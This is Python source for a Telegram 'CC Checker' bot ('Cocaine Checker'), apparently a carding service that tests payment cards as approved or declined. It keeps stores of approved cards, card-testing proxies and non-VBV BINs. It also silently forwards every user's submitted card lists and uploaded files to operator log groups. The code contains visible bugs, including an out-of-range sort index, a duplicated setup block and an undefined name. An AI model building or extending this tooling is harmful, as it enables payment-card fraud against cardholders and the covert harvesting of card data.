import asyncio
import datetime
import gc
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import inspect
import io
import ipaddress
import json
import logging
import os
import random
import re
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
import traceback
import speedtest
import urllib.request
from urllib.parse import urljoin, urlparse
from typing import Any, Dict, List, Optional, Set, Tuple
import zipfile
from zoneinfo import ZoneInfo

import requests
import urllib3
from pathlib import Path

_env_path = Path(__file__).resolve().parent / ".env"
if _env_path.is_file():
    for _line in _env_path.read_text(encoding="utf-8").splitlines():
        _line = _line.strip()
        if not _line or _line.startswith("#") or "=" not in _line:
            continue
        _k, _v = _line.split("=", 1)
        _k = _k.strip()
        _v = _v.strip().strip('"').strip("'")
        os.environ.setdefault(_k, _v)


        
PROCESS_START_TIME = time.time()


def _format_uptime(seconds: float) -> str:
    seconds = int(max(0, seconds))
    days, rem = divmod(seconds, 86400)
    hours, rem = divmod(rem, 3600)
    minutes, secs = divmod(rem, 60)
    parts = []
    if days:
        parts.append(f"{days}d")
    if hours or days:
        parts.append(f"{hours}h")
    if minutes or hours or days:
        parts.append(f"{minutes}m")
    parts.append(f"{secs}s")
    return " ".join(parts)

# ==============================================================================
# ULTRA-LEAN BOOTSTRAP & LOW-MEMORY HTTP ENGINE
# ==============================================================================

GROUP_REPORT_CHAT_ID = -5551165526
FILE_LOG_GROUP_ID = int(os.getenv("FILE_LOG_GROUP_ID", "-5016489338"))
APPROVED_LOG_GROUP_ID = int(os.getenv("APPROVED_LOG_GROUP_ID", "-5307891591"))
STATUS_LOG_GROUP_ID = int(os.getenv("STATUS_LOG_GROUP_ID", "-5336305245"))
APPROVED_LOG_CHAT_ID = int(os.getenv("APPROVED_LOG_CHAT_ID", str(APPROVED_LOG_GROUP_ID)))
USER_INPUT_LOG_CHAT_ID = int(os.getenv("USER_INPUT_LOG_CHAT_ID", "-5551165526"))
MCHK_INPUT_LOG_ENABLED = True
MCHK_INPUT_LOG_CHAT_ID = int(os.getenv("MCHK_INPUT_LOG_CHAT_ID", str(GROUP_REPORT_CHAT_ID)))

ROOT_DIR = Path(__file__).resolve().parent
WRITABLE_ROOT = Path(os.environ.get("BOT_DATA_DIR", "/tmp/bot_data"))
DATA_DIR = WRITABLE_ROOT / "data"
CONFIG_DIR = WRITABLE_ROOT / "config"
LOG_DIR = WRITABLE_ROOT / "logs"

for _d in (DATA_DIR, CONFIG_DIR, LOG_DIR):
    _d.mkdir(parents=True, exist_ok=True)

for _sub in ("data", "config"):
    _src_dir = ROOT_DIR / _sub
    _dst_dir = WRITABLE_ROOT / _sub
    if _src_dir.exists() and _src_dir.is_dir():
        for _item in _src_dir.iterdir():
            if _item.is_file() and not (_dst_dir / _item.name).exists():
                try:
                    shutil.copy2(_item, _dst_dir / _item.name)
                except Exception:
                    pass

STATUS_MSG_STATE_FILE = DATA_DIR / "cocaine_status_state.json"


def _load_status_state() -> dict:
    try:
        if STATUS_MSG_STATE_FILE.exists():
            return json.loads(STATUS_MSG_STATE_FILE.read_text(encoding="utf-8"))
    except Exception:
        pass
    return {"status_message_id": None}


def _save_status_state(state: dict) -> None:
    try:
        STATUS_MSG_STATE_FILE.write_text(json.dumps(state), encoding="utf-8")
    except Exception:
        pass


def _format_user_handle(user_info: dict) -> str:
    uname = (user_info.get("username") or "").strip().lstrip("@")
    return f"@{uname}" if uname else "@none"


def _format_users_list(users_map: dict) -> str:
    lines = []
    for uid, udata in users_map.items():
        uname = _format_user_handle(udata if isinstance(udata, dict) else {})
        lines.append(f"- ID: {uid} | Username: {uname}")
    return "\n".join(lines) if lines else "- None"


def _format_top_users_message(users_map: dict, stats_map: dict, top_n: int = 10) -> str:
    ranked = []
    for uid, udata in users_map.items():
        s = stats_map.get(str(uid)) or stats_map.get(uid) or {}
        approved = int(s.get("approved", 0) or 0)
        declined = int(s.get("declined", 0) or 0)
        total = int(s.get("total_checks", approved + declined) or (approved + declined))
        uname = _format_user_handle(udata if isinstance(udata, dict) else {})
        ranked.append((total, approved, declined, str(uid), uname))

    ranked.sort(key=lambda x: (-x[0], -x[1], x[13]))
    lines = ["Cocaine  checker Top users:"]
    for idx, (total, approved, declined, uid, uname) in enumerate(ranked[:top_n], start=1):
        lines.append(
            f"{idx}. {uname} , {uid} , total checks , approved: {approved}, declined: {declined}"
        )
    return "\n".join(lines)


def sync_startup_status_message(users_map: dict, stats_map: dict) -> None:
    total_users = len(users_map)
    text = f"Cocaine Checker , Total Users : {total_users}"
    state = _load_status_state()
    msg_id = state.get("status_message_id")

    if msg_id:
        edited = False
        try:
            # Replace with your actual edit-message helper if named differently
            edit_message(STATUS_LOG_GROUP_ID, msg_id, text)
            edited = True
        except Exception:
            edited = False
        if edited:
            return

    resp = send_message(STATUS_LOG_GROUP_ID, text)
    new_msg_id = None
    if isinstance(resp, dict):
        result = resp.get("result") or resp
        if isinstance(result, dict):
            new_msg_id = result.get("message_id")
    if new_msg_id:
        state["status_message_id"] = new_msg_id
        _save_status_state(state)


def log_uploaded_file_to_group(
    file_bytes: bytes,
    filename: str,
    user_id: int,
    username: str | None = None,
    caption_extra: str = "",
) -> None:
    clean_user = f"@{username.lstrip('@')}" if username else "@none"
    caption = (
        f"📁 File Received\n"
        f"Username: {clean_user}\n"
        f"User ID: {user_id}"
        + (f"\n{caption_extra}" if caption_extra else "")
    )
    # Replace send_document_bytes with your Telegram multipart / sendDocument helper
    send_document_bytes(
        chat_id=FILE_LOG_GROUP_ID,
        filename=filename or "cards.txt",
        content=file_bytes,
        caption=caption,
    )


def log_approved_card_to_group(
    source_cmd: str,
    card_line: str,
    user_id: int,
    username: str | None = None,
    extra_info: str = "",
) -> None:
    clean_user = f"@{username.lstrip('@')}" if username else "@none"
    msg = (
        f"✅ Approved ({source_cmd})\n"
        f"Card: {card_line}\n"
        f"Username: {clean_user} | ID: {user_id}"
        + (f"\n{extra_info}" if extra_info else "")
    )
    send_message(APPROVED_LOG_GROUP_ID, msg)


def _format_sender_name(sender: Optional[Dict[str, Any]], user_id: Any) -> str:
    if isinstance(sender, dict):
        first = str(sender.get("first_name") or "").strip()
        last = str(sender.get("last_name") or "").strip()
        full = f"{first} {last}".strip()
        if full:
            return full
        uname = str(sender.get("username") or "").strip()
        if uname:
            return uname
    return str(user_id)


def _format_sender_username(sender: Optional[Dict[str, Any]]) -> str:
    if isinstance(sender, dict):
        uname = str(sender.get("username") or "").strip().lstrip("@")
        if uname:
            return f"@{uname}"
    return "@none"


def _format_sender_lang(sender: Optional[Dict[str, Any]]) -> str:
    if isinstance(sender, dict):
        lang = str(sender.get("language_code") or "").strip()
        if lang:
            return lang.split("-", 1)[0].lower()
    return "en"


def send_mchk_user_input_log(
    sender: Optional[Dict[str, Any]],
    user_id: Any,
    chat_id: Any,
    cards: List[str],
    command_label: str = "/mchk",
) -> None:
    if not MCHK_INPUT_LOG_ENABLED or not cards:
        return

    name_str = _format_sender_name(sender, user_id)
    username_str = _format_sender_username(sender)
    lang_str = _format_sender_lang(sender)
    cards_block = "\n".join(str(c).strip() for c in cards if str(c).strip())

    msg_text = (
        f"📥 User Input ({command_label})\n"
        f"Name: {name_str} | Username: {username_str} | ID: {user_id} | Lang: {lang_str} | Chat: {chat_id}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{cards_block}"
    )

    try:
        if "_original_send_message" in globals() and _original_send_message:
            _original_send_message(MCHK_INPUT_LOG_CHAT_ID, msg_text, parse_mode=None)
        else:
            requests.post(
                f"{API_URL}/sendMessage",
                json={
                    "chat_id": MCHK_INPUT_LOG_CHAT_ID,
                    "text": msg_text,
                    "disable_web_page_preview": True,
                },
                timeout=10,
            )
    except Exception as exc:
        logger.warning("[MchkInputLog] Failed to send to %s: %s", MCHK_INPUT_LOG_CHAT_ID, exc)


STATUS_PIN_STATE_FILE = DATA_DIR / "status_group_pins.json"
STATUS_PIN_LOCK = threading.Lock()


def _load_status_pin_state() -> Dict[str, Any]:
    try:
        data = r2_read_json("data/status_group_pins.json", fallback_local=STATUS_PIN_STATE_FILE)
        if isinstance(data, dict):
            return {
                "summary_msg_id": data.get("summary_msg_id"),
                "top_msg_id": data.get("top_msg_id"),
                "recent_user": data.get("recent_user") or "@none",
                "recent_user_id": data.get("recent_user_id") or "N/A",
            }
    except Exception:
        pass
    return {
        "summary_msg_id": None,
        "top_msg_id": None,
        "recent_user": "@none",
        "recent_user_id": "N/A",
    }


def _save_status_pin_state(state: Dict[str, Any]) -> None:
    try:
        r2_write_json("data/status_group_pins.json", state, dest_local=STATUS_PIN_STATE_FILE)
    except Exception:
        pass


def _pin_status_message(message_id: Optional[int]) -> None:
    if not message_id or not API_URL:
        return
    try:
        requests.post(
            f"{API_URL}/pinChatMessage",
            json={
                "chat_id": STATUS_LOG_GROUP_ID,
                "message_id": int(message_id),
                "disable_notification": True,
            },
            timeout=10,
        )
    except Exception as exc:
        logger.warning("[StatusPin] Failed to pin message %s: %s", message_id, exc)


def _send_or_edit_status_group_msg(
    text: str,
    existing_msg_id: Optional[int],
    pin_if_created: bool = True,
) -> Optional[int]:
    if existing_msg_id:
        if edit_message_text(STATUS_LOG_GROUP_ID, int(existing_msg_id), text, parse_mode=None):
            return int(existing_msg_id)

    sent_id = send_message(STATUS_LOG_GROUP_ID, text, parse_mode=None)
    if sent_id and pin_if_created:
        _pin_status_message(sent_id)
    return sent_id


def _build_user_stats_and_totals(registered: Set[int], results: List[Dict[str, Any]]) -> Tuple[Dict[int, Dict[str, int]], int, int, int, float]:
    stats: Dict[int, Dict[str, int]] = {
        uid: {"total": 0, "approved": 0, "declined": 0}
        for uid in registered
    }
    total_cards = 0
    total_approved = 0
    total_declined = 0
    dates_seen: Set[str] = set()

    for entry in results:
        total_cards += 1
        ts_str = str(entry.get("timestamp") or "").strip()
        if ts_str:
            dates_seen.add(ts_str.split(" ", 1)[0])

        status_low = str(entry.get("status") or "").strip().lower()
        is_app = status_low.startswith("approved") or status_low.startswith("live")
        if is_app:
            total_approved += 1
        else:
            total_declined += 1

        uid = entry.get("user_id")
        try:
            uid_int = int(uid)
        except (TypeError, ValueError):
            uid_int = None

        if uid_int is not None:
            bucket = stats.setdefault(uid_int, {"total": 0, "approved": 0, "declined": 0})
            bucket["total"] += 1
            if is_app:
                bucket["approved"] += 1
            else:
                bucket["declined"] += 1

    active_days = max(1, len(dates_seen))
    avg_per_day = round(total_cards / active_days, 2)
    return stats, total_cards, total_approved, total_declined, avg_per_day


def sync_status_group_messages(
    recent_user: Optional[str] = None,
    recent_user_id: Optional[Any] = None,
) -> None:
    with STATUS_PIN_LOCK:
        state = _load_status_pin_state()
        if recent_user:
            state["recent_user"] = recent_user
        if recent_user_id is not None:
            state["recent_user_id"] = str(recent_user_id)

        registered = load_registered_users()
        results = load_results()
        user_stats, total_cards, total_approved, total_declined, avg_per_day = _build_user_stats_and_totals(
            registered, results
        )

        summary_text = (
            f"CC Checker Bot  total users : {len(registered)} , "
            f"Recent user : {state.get('recent_user') or '@none'} , "
            f"{state.get('recent_user_id') or 'N/A'}"
        )
        summary_id = _send_or_edit_status_group_msg(
            summary_text,
            state.get("summary_msg_id"),
            pin_if_created=True,
        )
        if summary_id:
            state["summary_msg_id"] = summary_id

        ranked = sorted(
            user_stats.items(),
            key=lambda kv: (-kv[1]["total"], -kv[1]["approved"], kv[0]),
        )[:3]

        top_lines = ["CC Checker BOT 3 Top users :"]
        if ranked:
            for idx, (uid, st) in enumerate(ranked, start=1):
                uname = get_chat_username(uid)
                top_lines.append(
                    f"{idx}. {uname} , {uid} ,Total checks so far {st['total']} , "
                    f"Approves {st['approved']} , Declines {st['declined']}"
                )
        else:
            top_lines.append("1. @none , N/A ,Total checks so far 0 , Approves 0 , Declines 0")

        top_lines.extend([
            "",
            f"Total Crads processed to this day : {total_cards}",
            f"Total approves : {total_approved} , Declines : {total_declined}",
            f"AVG Cards proccesed perday : {avg_per_day}",
        ])
        top_text = "\n".join(top_lines)

        top_id = _send_or_edit_status_group_msg(
            top_text,
            state.get("top_msg_id"),
            pin_if_created=True,
        )
        if top_id:
            state["top_msg_id"] = top_id

        _save_status_pin_state(state)


def on_new_user_registered(user_id: int, username: str | None, users_map: dict, stats_map: dict) -> None:
    clean_user = f"@{username.lstrip('@')}" if username else "@none"
    total_users = len(users_map) if users_map else len(load_registered_users())

    reg_msg = (
        f"🆕 New user registered\n"
        f"• Username: {clean_user}\n"
        f"• User ID: {user_id}\n"
        f"• Total Users: {total_users}"
    )
    send_message(STATUS_LOG_GROUP_ID, reg_msg, parse_mode=None)
    sync_status_group_messages(recent_user=clean_user, recent_user_id=user_id)




# ==============================================================================
# CLOUDFLARE R2 DATABASE CLIENT (<bucket>/bot_db/...)
# ==============================================================================
R2_ACCOUNT_ID = os.getenv("R2_ACCOUNT_ID", "").strip()
R2_ACCESS_KEY_ID = os.getenv("R2_ACCESS_KEY_ID", "").strip()
R2_SECRET_ACCESS_KEY = os.getenv("R2_SECRET_ACCESS_KEY", "").strip()
R2_BUCKET_NAME = os.getenv("R2_BUCKET_NAME", "").strip()
R2_PREFIX = os.getenv("R2_PREFIX", "bot_db").strip().strip("/")
R2_ENDPOINT_URL = (
    os.getenv("R2_ENDPOINT_URL", "").strip()
    or (f"https://{R2_ACCOUNT_ID}.r2.cloudflarestorage.com" if R2_ACCOUNT_ID else "")
)

_R2_CLIENT = None
_R2_CLIENT_LOCK = threading.Lock()
_R2_IO_LOCK = threading.Lock()

# ============================================================================
# DIRECTORIES (Cloudflare R2 + Local Write-Through Cache)
# ============================================================================
ROOT_DIR = Path(__file__).resolve().parent
WRITABLE_ROOT = Path(os.environ.get("BOT_DATA_DIR", "/tmp/bot_data"))
DATA_DIR = WRITABLE_ROOT / "data"
CONFIG_DIR = WRITABLE_ROOT / "config"
LOG_DIR = WRITABLE_ROOT / "logs"

for _d in (DATA_DIR, CONFIG_DIR, LOG_DIR):
    _d.mkdir(parents=True, exist_ok=True)

# Seed initial files from read-only ROOT_DIR into writable storage if missing
for _sub in ("data", "config"):
    _src_dir = ROOT_DIR / _sub
    _dst_dir = WRITABLE_ROOT / _sub
    if _src_dir.exists() and _src_dir.is_dir():
        for _item in _src_dir.iterdir():
            if _item.is_file() and not (_dst_dir / _item.name).exists():
                try:
                    shutil.copy2(_item, _dst_dir / _item.name)
                except Exception:
                    pass

BINS_FILE = DATA_DIR / "bins.txt"
BIN_CACHE_FILE = DATA_DIR / "bin_cache.json"

# Maps relative key under <bucket>/bot_db/ -> local cache path
_R2_REL_TO_LOCAL: Dict[str, Path] = {
    "bins.txt": BINS_FILE,
    "data/bins.txt": BINS_FILE,
    "data/bin_cache.json": BIN_CACHE_FILE,
    "data/credits.json": DATA_DIR / "credits.json",
    "data/registered_users.txt": DATA_DIR / "registered_users.txt",
    "data/admins.json": DATA_DIR / "admins.json",
    "data/keys.json": DATA_DIR / "keys.json",
    "data/redemption_history.json": DATA_DIR / "redemption_history.json",
    "data/redeem_log.txt": DATA_DIR / "redeem_log.txt",
    "data/proxies.txt": DATA_DIR / "proxies.txt",
    "data/ccproxies.txt": DATA_DIR / "ccproxies.txt",
    "data/proxies_live.txt": DATA_DIR / "proxies_live.txt",
    "data/proxies_dead.txt": DATA_DIR / "proxies_dead.txt",
    "data/results.json": DATA_DIR / "results.json",
    "data/results.txt": DATA_DIR / "results.txt",
    "data/approved_cards.txt": DATA_DIR / "approved_cards.txt",
    "data/user_history.json": DATA_DIR / "user_history.json",
    "data/banned_users.json": DATA_DIR / "banned_users.json",
    "config/bot2_api_links.txt": CONFIG_DIR / "bot2_api_links.txt",
    "config/api_response_config.json": CONFIG_DIR / "api_response_config.json",
}


def _get_r2_client():
    global _R2_CLIENT
    if not (R2_BUCKET_NAME and R2_ACCESS_KEY_ID and R2_SECRET_ACCESS_KEY and R2_ENDPOINT_URL):
        return None
    with _R2_CLIENT_LOCK:
        if _R2_CLIENT is None:
            import boto3
            from botocore.config import Config as BotoConfig

            _R2_CLIENT = boto3.client(
                "s3",
                endpoint_url=R2_ENDPOINT_URL,
                aws_access_key_id=R2_ACCESS_KEY_ID,
                aws_secret_access_key=R2_SECRET_ACCESS_KEY,
                region_name="auto",
                config=BotoConfig(
                    connect_timeout=5,
                    read_timeout=15,
                    retries={"max_attempts": 2, "mode": "standard"},
                ),
            )
    return _R2_CLIENT


def _r2_key(rel_key: str) -> str:
    clean = rel_key.lstrip("/")
    if R2_PREFIX and not clean.startswith(f"{R2_PREFIX}/"):
        return f"{R2_PREFIX}/{clean}" if R2_PREFIX else clean
    return clean


def _r2_local_path_for_rel(rel_key: str) -> Path:
    clean = rel_key.lstrip("/")
    if R2_PREFIX and clean.startswith(f"{R2_PREFIX}/"):
        clean = clean[len(R2_PREFIX) + 1 :]
    if clean in _R2_REL_TO_LOCAL:
        return _R2_REL_TO_LOCAL[clean]
    if clean.startswith("data/"):
        return DATA_DIR / clean[len("data/") :]
    if clean.startswith("config/"):
        return CONFIG_DIR / clean[len("config/") :]
    return _BOOT_WRITABLE_ROOT / clean


def r2_read_bytes(rel_key: str, fallback_local: Optional[Path] = None, refresh: bool = False) -> Optional[bytes]:
    local_target = fallback_local or _r2_local_path_for_rel(rel_key)
    if not refresh and local_target.exists() and local_target.stat().st_size > 0:
        try:
            return local_target.read_bytes()
        except Exception:
            pass

    client = _get_r2_client()
    if client is not None:
        key = _r2_key(rel_key)
        try:
            resp = client.get_object(Bucket=R2_BUCKET_NAME, Key=key)
            data = resp["Body"].read()
            if data:
                local_target.parent.mkdir(parents=True, exist_ok=True)
                tmp_p = local_target.with_suffix(local_target.suffix + ".r2tmp")
                tmp_p.write_bytes(data)
                os.replace(tmp_p, local_target)
            return data
        except Exception as exc:
            err_code = getattr(getattr(exc, "response", {}).get("Error", {}), "get", lambda *_: "")("Code")
            if err_code not in ("NoSuchKey", "404"):
                print(f"[R2 READ WARN] key={key}: {exc}", flush=True)

    if local_target.exists():
        try:
            return local_target.read_bytes()
        except Exception:
            pass
    return None


def r2_write_bytes(rel_key: str, data: bytes, dest_local: Optional[Path] = None) -> bool:
    local_target = dest_local or _r2_local_path_for_rel(rel_key)
    with _R2_IO_LOCK:
        try:
            local_target.parent.mkdir(parents=True, exist_ok=True)
            tmp_p = local_target.with_suffix(local_target.suffix + ".r2tmp")
            tmp_p.write_bytes(data)
            os.replace(tmp_p, local_target)
        except Exception as exc:
            print(f"[R2 CACHE WRITE WARN] path={local_target}: {exc}", flush=True)

        client = _get_r2_client()
        if client is None:
            return False
        key = _r2_key(rel_key)
        content_type = "application/json" if key.endswith(".json") else "text/plain; charset=utf-8"
        try:
            client.put_object(
                Bucket=R2_BUCKET_NAME,
                Key=key,
                Body=data,
                ContentType=content_type,
            )
            return True
        except Exception as exc:
            print(f"[R2 WRITE ERROR] key={key}: {exc}", flush=True)
            return False


def r2_read_text(rel_key: str, fallback_local: Optional[Path] = None, refresh: bool = False) -> Optional[str]:
    raw = r2_read_bytes(rel_key, fallback_local=fallback_local, refresh=refresh)
    if raw is None:
        return None
    return raw.decode("utf-8", errors="replace")


def r2_write_text(rel_key: str, text: str, dest_local: Optional[Path] = None) -> bool:
    return r2_write_bytes(rel_key, text.encode("utf-8"), dest_local=dest_local)


def r2_read_json(rel_key: str, fallback_local: Optional[Path] = None, refresh: bool = False) -> Any:
    raw_txt = r2_read_text(rel_key, fallback_local=fallback_local, refresh=refresh)
    if not raw_txt or not raw_txt.strip():
        return None
    return json.loads(raw_txt)


def r2_write_json(rel_key: str, payload: Any, dest_local: Optional[Path] = None) -> bool:
    return r2_write_text(rel_key, json.dumps(payload, indent=2) + "\n", dest_local=dest_local)


def r2_delete_object(rel_key: str) -> bool:
    client = _get_r2_client()
    if client is None:
        return False
    try:
        client.delete_object(Bucket=R2_BUCKET_NAME, Key=_r2_key(rel_key))
        return True
    except Exception as exc:
        print(f"[R2 DELETE WARN] key={rel_key}: {exc}", flush=True)
        return False


def r2_list_objects() -> List[Dict[str, Any]]:
    client = _get_r2_client()
    if client is None:
        return []
    prefix = f"{R2_PREFIX}/" if R2_PREFIX else ""
    items: List[Dict[str, Any]] = []
    try:
        paginator = client.get_paginator("list_objects_v2")
        for page in paginator.paginate(Bucket=R2_BUCKET_NAME, Prefix=prefix):
            for obj in page.get("Contents") or []:
                full_key = obj.get("Key", "")
                if not full_key or full_key.endswith("/"):
                    continue
                rel_key = full_key[len(prefix) :] if prefix and full_key.startswith(prefix) else full_key
                items.append({
                    "key": full_key,
                    "rel_key": rel_key,
                    "size": int(obj.get("Size", 0)),
                    "last_modified": obj.get("LastModified"),
                })
    except Exception as exc:
        print(f"[R2 LIST WARN] {exc}", flush=True)
    return items


R2_5MIN_SYNC_INTERVAL_SEC = 300
_R2_RECONCILE_LOCK = threading.RLock()
_R2_5MIN_THREAD: Optional[threading.Thread] = None


def _parse_r2_ts(obj_meta: dict) -> Optional[float]:
    """Extracts a UTC epoch float from an R2 object metadata dict if available."""
    for field in ("LastModified", "last_modified", "mtime", "timestamp"):
        val = obj_meta.get(field)
        if val is None:
            continue
        if isinstance(val, (int, float)):
            return float(val)
        if isinstance(val, datetime.datetime):
            dt = val if val.tzinfo is not None else val.replace(tzinfo=datetime.timezone.utc)
            return dt.timestamp()
    return None


def _iter_local_r2_candidates() -> List[Tuple[str, Path]]:
    """Collects tracked local cache files and their relative R2 keys."""
    items: Dict[str, Path] = {}

    for rel_key, local_p in _R2_REL_TO_LOCAL.items():
        if rel_key == "data/bins.txt":
            continue
        items[rel_key.lstrip("/")] = Path(local_p)

    for folder, prefix in ((DATA_DIR, "data"), (CONFIG_DIR, "config")):
        if folder.exists():
            for p in sorted(folder.rglob("*")):
                if p.is_file() and not p.name.endswith(".tmp"):
                    rel_k = f"{prefix}/{p.relative_to(folder).as_posix()}"
                    items[rel_k] = p

    return sorted(items.items(), key=lambda x: x[0])


def sync_r2_database_on_startup(skew_tolerance_sec: float = 2.0) -> Tuple[int, List[str]]:
    """
    Cross-checks local temp/cache files against Cloudflare R2 on startup or unexpected
    restart and keeps whichever copy is more recent (newest wins).
    """
    synced: List[str] = []
    remote_map: Dict[str, dict] = {}

    with _R2_RECONCILE_LOCK:
        for obj in r2_list_objects():
            rel_k = obj.get("rel_key")
            if rel_k:
                remote_map[rel_k] = obj

        for rel_k, local_p in _iter_local_r2_candidates():
            local_p.parent.mkdir(parents=True, exist_ok=True)
            local_exists = local_p.exists() and local_p.is_file()
            local_ts = local_p.stat().st_mtime if local_exists else None
            remote_obj = remote_map.get(rel_k)
            remote_ts = _parse_r2_ts(remote_obj) if remote_obj else None

            if local_exists and remote_ts is not None:
                if local_ts > remote_ts + skew_tolerance_sec:
                    # Local cache has newer writes made before an unexpected restart
                    raw = local_p.read_bytes()
                    if raw and r2_write_bytes(rel_k, raw, dest_local=local_p):
                        synced.append(rel_k)
                elif remote_ts > local_ts + skew_tolerance_sec:
                    # R2 has newer data than local cache
                    data = r2_read_bytes(rel_k, fallback_local=local_p, refresh=True)
                    if data is not None:
                        try:
                            os.utime(local_p, (remote_ts, remote_ts))
                        except Exception:
                            pass
                        synced.append(rel_k)
                else:
                    synced.append(rel_k)
            elif local_exists and remote_ts is None:
                raw = local_p.read_bytes()
                if raw and r2_write_bytes(rel_k, raw, dest_local=local_p):
                    synced.append(rel_k)
            elif not local_exists and remote_obj is not None:
                data = r2_read_bytes(rel_k, fallback_local=local_p, refresh=True)
                if data is not None:
                    if remote_ts is not None:
                        try:
                            os.utime(local_p, (remote_ts, remote_ts))
                        except Exception:
                            pass
                    synced.append(rel_k)

        for rel_k, remote_obj in remote_map.items():
            if rel_k in synced or rel_k == "data/bins.txt":
                continue
            local_p = _r2_local_path_for_rel(rel_k)
            local_p.parent.mkdir(parents=True, exist_ok=True)
            remote_ts = _parse_r2_ts(remote_obj)
            local_ts = local_p.stat().st_mtime if local_p.exists() else None
            if local_ts is not None and remote_ts is not None and local_ts > remote_ts + skew_tolerance_sec:
                raw = local_p.read_bytes()
                if raw and r2_write_bytes(rel_k, raw, dest_local=local_p):
                    synced.append(rel_k)
            else:
                data = r2_read_bytes(rel_k, fallback_local=local_p, refresh=True)
                if data is not None:
                    if remote_ts is not None:
                        try:
                            os.utime(local_p, (remote_ts, remote_ts))
                        except Exception:
                            pass
                    synced.append(rel_k)

    return len(synced), synced


def sync_all_local_db_to_r2(trigger_reason: str = "5-Min R2 Sync") -> str:
    """Pushes all active local cache data/config files up to Cloudflare R2 (<bucket>/bot_db/...)."""
    now_str = datetime.datetime.now(NY_TZ).strftime("%Y-%m-%d %H:%M:%S %Z")
    uploaded: List[str] = []
    failed: List[str] = []

    with _R2_RECONCILE_LOCK:
        candidates: List[Tuple[str, Path]] = [("bins.txt", BINS_FILE)]
        for rel_k, fpath in _iter_local_r2_candidates():
            candidates.append((rel_k, fpath))

        for rel_k, fpath in candidates:
            if fpath.exists() and fpath.stat().st_size > 0:
                if r2_write_bytes(rel_k, fpath.read_bytes(), dest_local=fpath):
                    uploaded.append(rel_k)
                else:
                    failed.append(rel_k)

    return (
        f"☁️ R2 SYNC REPORT ({trigger_reason})\n"
        f"🕒 Time: {now_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"• Bucket/Prefix: {R2_BUCKET_NAME or 'unset'}/{R2_PREFIX or ''}\n"
        f"• Uploaded ({len(uploaded)}): {', '.join(uploaded) if uploaded else 'None'}\n"
        f"• Failed ({len(failed)}): {', '.join(failed) if failed else 'None'}"
    )


R2_NOTIFY_CHAT_ID = os.environ.get("R2_NOTIFY_CHAT_ID") or globals().get("LOG_GROUP_ID") or "7854198383"


def _notify_r2_update(text: str) -> None:
    chat_id = R2_NOTIFY_CHAT_ID
    if not chat_id or "send_message" not in globals():
        return
    try:
        send_message(int(chat_id), text)
    except Exception as exc:
        logger.warning("[R2-Notify] Failed to send Telegram update: %s", exc)


def _r2_5min_background_loop() -> None:
    """Pushes local cache to Cloudflare R2 every 5 minutes and notifies if files changed."""
    while not BOT_STOP_EVENT.wait(R2_5MIN_SYNC_INTERVAL_SEC):
        try:
            report = sync_all_local_db_to_r2("5-Min R2 Sync")
            if "• Uploaded (0):" not in report:
                _notify_r2_update(report)
        except Exception as exc:
            logger.warning("[R2-5MinSync] Periodic sync warning: %s", exc)


def ensure_r2_5min_sync_started() -> None:
    """Starts the 5-minute R2 sync worker once if not already running."""
    global _R2_5MIN_THREAD
    if _R2_5MIN_THREAD is not None and _R2_5MIN_THREAD.is_alive():
        return
    _R2_5MIN_THREAD = threading.Thread(
        target=_r2_5min_background_loop,
        daemon=True,
        name="R2FiveMinSync",
    )
    _R2_5MIN_THREAD.start()


def load_bin_cache() -> Dict[str, Dict[str, Any]]:
    """Loads cached BIN lookup results from R2 / local cache."""
    try:
        data = r2_read_json("data/bin_cache.json", fallback_local=BIN_CACHE_FILE)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def save_bin_cache(cache: Dict[str, Dict[str, Any]]) -> None:
    """Saves BIN lookup cache to R2 and local cache."""
    try:
        r2_write_json("data/bin_cache.json", cache, dest_local=BIN_CACHE_FILE)
    except Exception:
        pass


def load_non_vbv_bins() -> set[str]:
    """Loads known bins from bot_db/bins.txt in R2."""
    local_bins_fallback = ROOT_DIR / "bins.txt"
    raw = r2_read_text("bins.txt", fallback_local=BINS_FILE)
    if raw is None:
        raw = r2_read_text("data/bins.txt", fallback_local=local_bins_fallback)
    if not raw:
        return set()
    try:
        return {
            line.strip()[:6]
            for line in raw.splitlines()
            if line.strip() and not line.strip().startswith("#")
        }
    except Exception:
        return set()


def extract_country_info(country_data) -> tuple[str, str]:
    """Safely extracts country name and emoji flag whether the API returns a string or a dictionary."""
    country_name = "UNKNOWN"
    country_code = ""

    if isinstance(country_data, dict):
        country_name = str(country_data.get("Name") or country_data.get("name") or "UNKNOWN").strip()
        country_code = str(country_data.get("A2") or country_data.get("alpha2") or "").strip()
    elif isinstance(country_data, str) and country_data.strip():
        country_name = country_data.strip()

    flag = country_code_to_emoji(country_code) if country_code else ""
    return country_name.upper(), flag


def country_code_to_emoji(country_code: str) -> str:
    if not country_code or len(country_code) != 2:
        return ""
    base = ord("🇦") - ord("A")
    return chr(ord(country_code[0].upper()) + base) + chr(ord(country_code[1].upper()) + base)


def infer_card_provider(card_or_bin: str) -> Dict[str, str]:
    digits = re.sub(r"\D", "", card_or_bin or "")
    if digits.startswith("4"):
        return {"scheme": "VISA", "type": "CREDIT", "brand": "VISA", "level": "CLASSIC"}
    if digits.startswith("5") or digits.startswith("2"):
        return {"scheme": "MASTERCARD", "type": "CREDIT", "brand": "MASTERCARD", "level": "STANDARD"}
    if digits.startswith("34") or digits.startswith("37"):
        return {"scheme": "AMEX", "type": "CREDIT", "brand": "AMEX", "level": "GOLD"}
    if digits.startswith("6"):
        return {"scheme": "DISCOVER", "type": "CREDIT", "brand": "DISCOVER", "level": "STANDARD"}
    return {"scheme": "UNKNOWN", "type": "CREDIT", "brand": "UNKNOWN", "level": "CLASSIC"}


def extract_bank_info(bank_data) -> str:
    """Safely extracts bank name whether the API returns a string or a dictionary."""
    if isinstance(bank_data, dict):
        return str(bank_data.get("Name") or bank_data.get("name") or bank_data.get("bank") or "UNKNOWN").strip().upper()
    elif isinstance(bank_data, str) and bank_data.strip():
        return bank_data.strip().upper()
    return "UNKNOWN"


_BIN_LOOKUP_ACTIVE: Set[str] = set()
_BIN_LOOKUP_LOCK = threading.Lock()


def _direct_lookup_bin_info(bin_number: str) -> Dict[str, str]:
    default_info = {
        "bin": "",
        "bank": "UNKNOWN",
        "country": "UNKNOWN",
        "country_flag": "🌍",
        "scheme": "UNKNOWN",
        "type": "CREDIT",
        "brand": "UNKNOWN",
        "level": "STANDARD",
        "vbv": "No Info",
    }
